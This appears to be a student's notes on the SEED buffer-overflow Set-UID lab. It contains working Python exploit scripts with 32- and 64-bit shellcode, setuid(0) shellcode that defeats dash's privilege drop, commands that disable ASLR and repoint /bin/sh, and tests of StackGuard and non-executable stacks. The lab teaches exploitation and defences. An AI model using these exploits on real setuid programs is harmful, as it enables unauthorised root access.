---
tags:
aliases:
created: 2025-12-05 11:30:10
modified: 2026-02-09 14:21:13
visit-later: true
parent:
uid:
---
# Buffer Overflow Attack Lab (Set-UID Version)

[Homework Link](https://seedsecuritylabs.org/Labs_20.04/Files/Buffer_Overflow_Setuid/Buffer_Overflow_Setuid.pdf)
## Environment Setup

### Distinction between Real UID and Effective UID
> **Real UID** identifies the user who launched the process, while **Effective UID** is the user identity the kernel uses to decide what that process is allowed to do (its active privileges).

### Why Effective UID is necessary

### Disabling Countermeasures
For the environment set up I am turning off the following countermeasures:
- **Address Space Randomisation**: Enables picking a randomly picks addressees to determine where the random heap and stack start. `sudo sysctl -w kernel.randomize_va_space=0`
- Soft link `/bin/sh` from `bin/dash` to `bin/zsh` because while *`dash` and `bash`*  have a security check to verify  "if running in SET-UID context, drop privileges to the real UID", *zsh* does not.
	- Ultimately this will allow the user to run with root privileges that it won't return the set the UID to the users. Meaning disabling this countermeasure will give us access to a root shell. However, this alone cannot cause this exploit to be successful which is where buffer overflow comes into play.
	- `$ sudo ln -sf /bin/zsh /bin/sh`

Other counter measures include: StackGuard and Non-Executable Stack.

## Task 1: Getting Familiar with Shellcode
The primary purpose of buffer overflow is to inject malicious code into a target program so that code can be executed using the target program's privilege. Shell code is generally the language of choice for injected code. However, assembly code is considered the most effective.
### Compiling and running shellcode
![[Obsidian_Management/attachments/Pasted image 20251205174134.png|750]]
### Observations
After executing the shellcode and getting into a shell I checked whether the effective ID and user id are the same to find that there are no elevated privileges.
The make file had the `execstack` option enabled. This allows code s code to be executed from the stack; without this option, the program will fail because modern Linux architecture already has countermeasures in place to prevent code execution from the stack to specifically prevent buffer overflow attacks.
## Task 2: Understanding the Vulnerable Program
### Disabling Countermeasures
I had disable StackGuard and non-executable stack protections during compilation for the program to be executable on the stack.

### Compiling into Binary
After executing the commands below the `stack` binary file was compiled and is ready to execute.

![[Obsidian_Management/attachments/Pasted image 20251207160838.png|750]]

```bash[12/05/25]seed@VM:~/.../code$ gcc -DBUF_SIZE=100 -m32 -o stack -z execstack -fno-stack-protector stack.c
[12/05/25]seed@VM:~/.../code$ sudo chown root stack
[12/05/25]seed@VM:~/.../code$ sudo chmod 4755 stack 
[12/05/25]seed@VM:~/.../code$ 
```
### Verifying Permission and ownership changes
![[Obsidian_Management/attachments/Pasted image 20251207161503.png|750]]
To correctly execute stack I had to:
1. Change ownership of the program to root
2. THEN change the permission to `4755` to enable the SET-UID bit

| Group     | Permisions                                                                                                                                                  |
| --------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **User**  | user can read, write, execute the program AND setuid bit ON. This means when a user executes the program UID will be the actual UID and EUID  will be root. |
| **Group** | group can read / execute                                                                                                                                    |
| **other** | others can read and execute                                                                                                                                 |

The reason this is significant is because the SETUID bit makes the whole program run with **effective UID = root**, a buffer overflow lets the attacker run their own code with root privileges.

**Additional Decoding:**
**1**: Number of hardlinks to file
**root**: Owner
**Seed**: User group (Each use has a primary group with their name)
**15908**: file size in Bytes
## Task 3: Launching Attack on 32-bit Program (Level 1)
### Finding buffer length and addresses
Next step is figuring out the distance between the buffer's starting position and the place where the return address is stored.  To do this I am compiling the target program with the debug flag. `-g`. This is already handled by the make file.

**Extended base pointer (ebp)**: stores the address of the top of the current stack frame
### Investigation 
![[Obsidian_Management/attachments/Pasted image 20251207171000.png|750]]
- From the above output I can see that the address: 
	- ebp is 0xfffcb08
	- &Buffer is 0xfffca9c
- The difference in between ebp and &Buffer is 6C == 108 bytes.
- I should also account for the length of the actual return address. Since the compile with the `-m32` flag, it uses 32 bit pointers and return addresses. Therefore the return add dress is 4 bytes long. This means the final length of the offset is **112** (108 + 4).

### Launching Attack
The biggest challenge I faced was finding the correct value to set for ret so I have to experiment a few times. I finally realised to correctly make the program jump into my NOP (No Operation) sled and shellcode after the overflow, I needed the overwritten return address (`ret`) to point **somewhere inside this range** not directly where I expect the return address to be.

> **NOP sled** (No Operation) is essentially a `0x90` value in memory which is perceived as "This is an empty  instruction move to the next one". So when I stack a variety of them it essentially keeps pushing a instruction pointer forward until it lands on the target shellcode.
#### Modified exploit.py
```python
#!/usr/bin/python3
import sys

# Replaced the content with the actual shellcode
shellcode= (
  "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
  "\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31"
  "\xd2\x31\xc0\xb0\x0b\xcd\x80" 
).encode('latin-1')

# Filled the content with NOPs
content = bytearray(0x90 for i in range(517)) 

##################################################################
# Put the shellcode somewhere in the payload
start = len(content) - len(shellcode)               # Changed this number 
content[start:start + len(shellcode)] = shellcode

# Decide the return address value 
# and put it somewhere in the payload (where I want Instruction pointer to be)
ret    = 0xffffcbc0       # Changed this number 
offset = 112              # Changed this number 

L = 4      # 32-bit address (4 bytes)
content[offset:offset + L] = (ret).to_bytes(L,byteorder='little')
##################################################################
# Write the content to badfile
with open('badfile', 'wb') as f:
  f.write(content)
```

#### Output
![[Obsidian_Management/attachments/Pasted image 20251207201104.png|750]]

The above output showes that I have successfully obtained access to a root shell while I am still using my real user account. After running both `./explot.py ` and `./stack` with the crafted `badfile`, I obtained a `#` prompt. `id -u` returned `0` (effective UID = root), while `id -ru` returned `1000` (my normal user). This shows that the exploit spawned a root shell via the setuid-root program(effective id is 0), while my real user identity remained unchanged (id 1000).

> My VM restarted once and that required that I run the commands `sudo sysctl -w kernel.randomize_va_space=0` `sudo ln -sf /bin/zsh /bin/sh` again for this to work


## Task 4: Launching Attack without Knowing Buffer Size (Level 2)
In Level 2 I am not allowed to know the exact buffer size, so I cannot rely on the precise distance from the buffer to the saved return address. This naturally makes this more challenging.  However, I do know the range of the buffer size is $\text{BUF\_SIZE} \in [100, 200]$. I only know that the buffer size lies in the range `BUF_SIZE ∈ [100, 200]`, which means the saved return address will end up somewhere in a corresponding range of offsets inside the 517-byte input, but I don’t know exactly where. However, I am allowed to find the the buffer address to assist me in my computations. I can use `gdb` to get the exaction location of the buffer in the stack
### Getting buffer address for stack_L2_dbg
![[Obsidian_Management/attachments/Pasted image 20251213153555.png|750]]
Beginner of buffer address: 0xffffca60
### Modifying exploit.py
I call the variable `target_addr` because it is the address I want the CPU to jump to when `bof()` returns (the overwritten saved return address). `target_addr_bytes` is the 4-byte encoding of that address, which I write repeatedly into the payload so that one of those copies overwrites the real saved EIP, regardless of the exact buffer size.  Initially, I had to experiment with a range of valued to get a sense of the correct offset and I came to find that anything between 310 to 400 seemed to successfully. Below 310 I would get `illegal instruction` so that mean the offset wasn't sufficient.

```python
#!/usr/bin/python3
import sys

# Replaced the content with the actual shellcode
shellcode = (
    "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
    "\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31"
    "\xd2\x31\xc0\xb0\x0b\xcd\x80"
).encode('latin-1')

# Filled the whole 517-byte payload with NOPs
content = bytearray(0x90 for i in range(517))

########################################
# Put shellcode at the end of badfile
content[517 - len(shellcode):] = shellcode

# Decide the return address (where I want Instruction pointer to be)
ret = 0xffffca60 + 300 

L = 4 # 32-bit address (4 bytes)

# filled the beginning of the buffer with the target return address
for offset in range(50):
    content[offset*L : offset*L + L] = ret.to_bytes(L, byteorder='little')
    
########################################
# Writing the output badfile
with open('badfile', 'wb') as f:
    f.write(content)
```
### Execution
![[Obsidian_Management/attachments/Pasted image 20251211143039.png|750]]

### Observation
Compared to Level 1, where I overwrote the saved return address at a single known offset (112 bytes from the start of `buffer`), in Level 2 I used a NOP sled and overwrote the first 200 bytes of the input with a return address that points into the NOP/shellcode region. As a result the saved return address falls somewhere in the modified area and is overwritten with the same target address. This causes execution to jump into the NOP sled and slides into the shellcode using a single payload.

The absolute minimum return address offset that I could get to work is 314.

![[Obsidian_Management/attachments/Pasted image 20251213155019.png|850]]


## Task 5: Launching Attack on 64-bit Program (Level 3)
In 64-bit address space the highest two bytes are always zeros. This is problematic because `strcopy()` terminates too early as as it stops copying when it stumbles upon a zero-value. A possible workaround is that I can place the shellcode before the `ret` field so that it doesn't get dropped because of `strcopy()` default functionality.

After some research I also learnt that in x32 architecture, the instruction pointer is `ebp`, while in the x64 architecture, it is `rbp`. Just like in level 1, I used this to acquire the address of the buffer and the the address of `rbp` and buffer address.

![[Obsidian_Management/attachments/Pasted image 20251213155608.png|750]]
### Modifying explotit.py
- The first immediate change to the exploit file is using the 64-bit shellcode, which I copied from the shell_code.c file.\
- After various attempts with different numbers I realised there is something off about the addressed. it either had to be lower or higher than the actual address. After looking into it further I learnt that gdb adds its own "stack bias".
- To compute the stack bias: 
	- I first obtained `rbp` and `&buffer` while debugging. When running the program normally, the stack addresses were consistently shifted by a constant amount. I computed the shift as:  
		- `STACK_BIAS = buffer_normal_run - buffer_debug_run` (same for `rbp`).  
	
During execution, the stack addresses I observed initially were consistently shifted by **0x70 bytes (112)** during the actual exploit run. I treated this as a **stack bias** and added `+112` to the `rbp` and `buffer` addresses used in my calculations so the final return target matched the real runtime layout.

I also chose a `start` index for placing the shellcode inside the payload so that
1. the overwritten return address lands **inside the NOP sled before the shellcode**, allowing execution to slide into it
2. The shellcode does **not overlap** the bytes that I overwrite with the saved return address. Because any `start` within this safe range works, I tested values in increments of 10 and found that **110** worked. After moving the shellcode placement. I then adjusted the chosen return target accordingly so the jump still landed in the NOP sled (before the shellcode).

```python
#!/usr/bin/python3
import sys

# 64 bit shellcode
shellcode = (
  "\x48\x31\xd2\x52\x48\xb8\x2f\x62\x69\x6e"
  "\x2f\x2f\x73\x68\x50\x48\x89\xe7\x52\x57"
  "\x48\x89\xe6\x48\x31\xc0\xb0\x3b\x0f\x05"
).encode('latin-1')

L = 8
stack_bias = 112

# NOP sled
content = bytearray(0x90 for i in range(517))

# Place shellcode at an offset inside the payload; everything before it stays as NOPs (NOP sled).
# A range of values work as long as shellcode is after the landing point AND before the RIP overwrite region
start = 110
content[start:start + len(shellcode)] = shellcode

# Addresses measured from debugging were off by a constant amount in the real run.
# I apply a stack bias (+112) so the computed jump target matches the actual runtime stack layout.
rbp = 0x00007fffffffd940 + stack_bias  
buffer = 0x00007fffffffd870 + stack_bias 

# Choose a return address to land inside the NOP sled
# so execution slides forward (NOPs) into the shellcode placed at "start".
ret = (rbp - 110).to_bytes(L, byteorder="little") 

# Compute where the saved return address is located relative to the start of the buffer.
# Saved RIP is stored at (rbp + 8), so offset = (rbp + 8) - buffer = (rbp - buffer) + 8.
offset = rbp - buffer + L
content[offset:offset + L] = ret

with open('badfile', 'wb') as f:
    f.write(content)
```

### Execution
![[Obsidian_Management/attachments/Pasted image 20251213174517.png|750]]
### Observation
For the 64-bit program (Level 3), I reused the same NOP‐sled strategy but had to handle the fact that 64-bit user‐space addresses contain trailing zero bytes. Rather than writing a full 8‐byte address into the payload (which would make `strcpy` stop copying at the first `\x00`), I computed a valid stack address inside my NOP/shellcode region, converted it to 8-byte little‐endian, and overwrote only the lowest 6 bytes of the saved RIP while leaving the highest 2 bytes (zeros) unchanged. I sprayed these 6 bytes over multiple 8‐byte slots near the saved return address, so when the function returns, RIP jumps into my NOP sled and then executes the 64-bit shellcode, resulting in a root shell. The NOP sled reduces precision requirements, but address choice still required some fine tuning through trial and error.

This tell tells me 2 things:
- 64 bit rapidly complicates these attacks because of `strcpy()` functionality
- Additional bit arithmetic must be made to conclude where I can effectively inject my shellcode. However these were still fairly guess work and hard to compute exactly. In a real life situation I can imagine it would involve more spraying / for-looping to find workable values.

## Task 6: Launching Attack on 64-bit Program (Level 4)

This level is essentially the same as level 2 except for the buffer size is significantly smaller. This makes it harder. I am not entirely sure how to approach it but I believe I would have to find **Return-to-libc** exploit to use.

## Tasks 7: Defeating dash’s Countermeasure
In earlier tasks, I redirected `/bin/sh` to `zsh` because `dash` (and `bash`) refuse to preserve Set-UID root privileges when the **real UID** and **effective UID** differ. When a root-owned Set-UID program launches them, they detect $ruid ≠ euid$ and drop privileges by resetting the effective UID to the real UID.

To demonstrate this, I linked `/bin/sh` to `/bin/dash`, marked `a32.out` and `a64.out` as Set-UID, and ran them. In the resulting shell, the real and effective UIDs matched my normal user UID (not 0), confirming that `dash` downgrades privileges as a countermeasure.
### Reversing earlier -sf
![[Obsidian_Management/attachments/Pasted image 20251212213157.png|750]]
Now the earlier exploit no long works as we aren't using `zsh`
### Approach
To overcome `dash` in my buffer overflow attack, I make the real UID and effective UID the same (root) before launching the shell. I do this by adding a `setuid(0)` system call at the very beginning of my shellcode so `dash` no longer sees a UID mismatch and doesn’t drop privileges.

```c
#include <stdlib.h>
#include <stdio.h>
#include <string.h>

// Binary code for setuid(0) 
// 64-bit:  "\x48\x31\xff\x48\x31\xc0\xb0\x69\x0f\x05"
// 32-bit:  "\x31\xdb\x31\xc0\xb0\xd5\xcd\x80"


const char shellcode[] =
#if __x86_64__
  "\x48\x31\xff\x48\x31\xc0\xb0\x69\x0f\x05"
  "\x48\x31\xd2\x52\x48\xb8\x2f\x62\x69\x6e"
  "\x2f\x2f\x73\x68\x50\x48\x89\xe7\x52\x57"
  "\x48\x89\xe6\x48\x31\xc0\xb0\x3b\x0f\x05"
#else
  "\x31\xdb\x31\xc0\xb0\xd5\xcd\x80"
  "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f"
  "\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31"
  "\xd2\x31\xc0\xb0\x0b\xcd\x80"
#endif
;

int main(int argc, char **argv)
{
   char code[500];

   strcpy(code, shellcode);
   int (*func)() = (int(*)())code;

   func();
   return 1;
}
```

### Execution
#### First attempt
![[Obsidian_Management/attachments/Pasted image 20251212214548.png|750]]
My first attempt was **unsuccessful** because I **forgot to change ownership of the program to root** and then change the permission to 4755 to enable the Set-UID bit.

#### Second Attempt
![[Obsidian_Management/attachments/Pasted image 20251212215037.png|750]]

### Observation
This shows that even with `dash`'s existing countermeasure against this kind of attack it can still be circumvented by injecting the shellcode earlier. `dash` tries to prevent a buffer overflow from giving a real root shell, but it doesn’t actually stop the program from jumping into my injected code. Once my shellcode runs, I can set things up so the shell is started in a way that still gives me root. So the protection is not entirely effective.

In modern software such an exploit already has many counter measures in place such as 
- ASLR and PIE to randomise memory addresses 
- Control-flow integrity features which makes it harder to redirect execution
- Privileged Separation / sandboxing to reduce effective privileges of a malicious process.
## Task 8: Defeating Address Randomization
For this task I am going to try attempt to defeat the randomisation countermeasure on a 32-bit VM. This is easy because the the lower entropy for this architecture being 19 bits. $2^{19}$

![[Obsidian_Management/attachments/Pasted image 20251212225809.png|750]]
### Observation
The program took 3 minutes and 15 seconds attempting to brute force injecting shellcode into the stack. It eventually worked and granted me root access.

Modern Operating  systems implement Address Space Layout Randomization (ASLR) as a countermeasure. ASLR randomises memory regions placement each time a program runs, so important addresses become unpredictable and buffer overflow attacks become impractical. With ASLR enabled, addresses observed in a debugger aren’t consistent across runs, so only option is brute-forcing likely address ranges (e.g., buffer and frame pointer locations). 

In reality, however, this is unlikely to work as 64 bit systems have much higher entropy. Additionally, there is further countermeasure in place that would detect a brute-force attack immediately and stop it prematurely or something as simple as rate limiting.
## Tasks 9: Experimenting with Other Countermeasures
### Task 9.a: Turn on the StackGuard Protection

In this task I will test running the previous level 1 exploit with both StackGuard enabled and disabled and contrast them.
#### Execution without StackGuard
I firstly had to rerun `sudo sysctl -w kernel.randomize_va_space=0` to disable ASLR.

For the first attempt I am running the code with **StackGuard** disabled and compiling the program with the original flags `FLAGS    = -z execstack -fno-stack-protector`

![[Obsidian_Management/attachments/Pasted image 20251212235123.png]]

The exploit worked as expected just like in level 1 with the same behaviour.
#### Execution with StackGuard
To disable StackGuard I removed the `fno-stack-protector` flag from the makefile.
![[Obsidian_Management/attachments/Pasted image 20251212235308.png|750]]
![[Obsidian_Management/attachments/Pasted image 20251212235503.png|750]]
![[Obsidian_Management/attachments/Pasted image 20251212235536.png]]

#### Observation
**StackGuard** was able to immediately detect the buffer overflow attack and terminated the process. This is because StackGuard adds a **stack canary** between the local buffer and the saved control data (saved EBP and return address). When the function returns, the canary value is checked:
- If the canary is unchanged, execution continues normally.
- If the canary is overwritten (as happens in my buffer overflow), StackGuard detects the “stack smash” and  aborts the process before allowing access to the malicious return address.

### Task 9.b: Turn on the Non-executable Stack Protection
Modern Operating systems do not allow executable stacks, as they once did. Using in Ubuntu when using `gcc` we can also decide whether a program can be executable on the stack or not by using the flags `-z noexecstack` or `-z execstack` in compilation
#### Preparing files
I recompiled the shellcode execution files a32 and a64 once again without the `execstack` flag and executed them. However, according to documentation this is the default compile flag. I tested both to be safe.
#### Execution
##### Implicit

![[Obsidian_Management/attachments/Pasted image 20251213002142.png|750]]
##### Explicit
![[Obsidian_Management/attachments/Pasted image 20251213002829.png|750]]
#### Observation
Both execution resulted in a segmentation fault since now they were compiled without the ability of being executed in the stack. This is our buffer overflow attacks worked by putting shellcode on the stack and then jumping to it. If the program is compiled with the “non-executable stack” protection turned on, this no longer works. In GCC, this can be explicitly requested with the `-z noexecstack` option, but on many systems the stack is already non-executable by default.

This time, instead of giving me a shell, the program immediately crashes with a “Segmentation Fault” when it tries to execute the shellcode stored on the stack. This shows that the non-executable stack successfully blocks my “run code from the stack” style buffer overflow.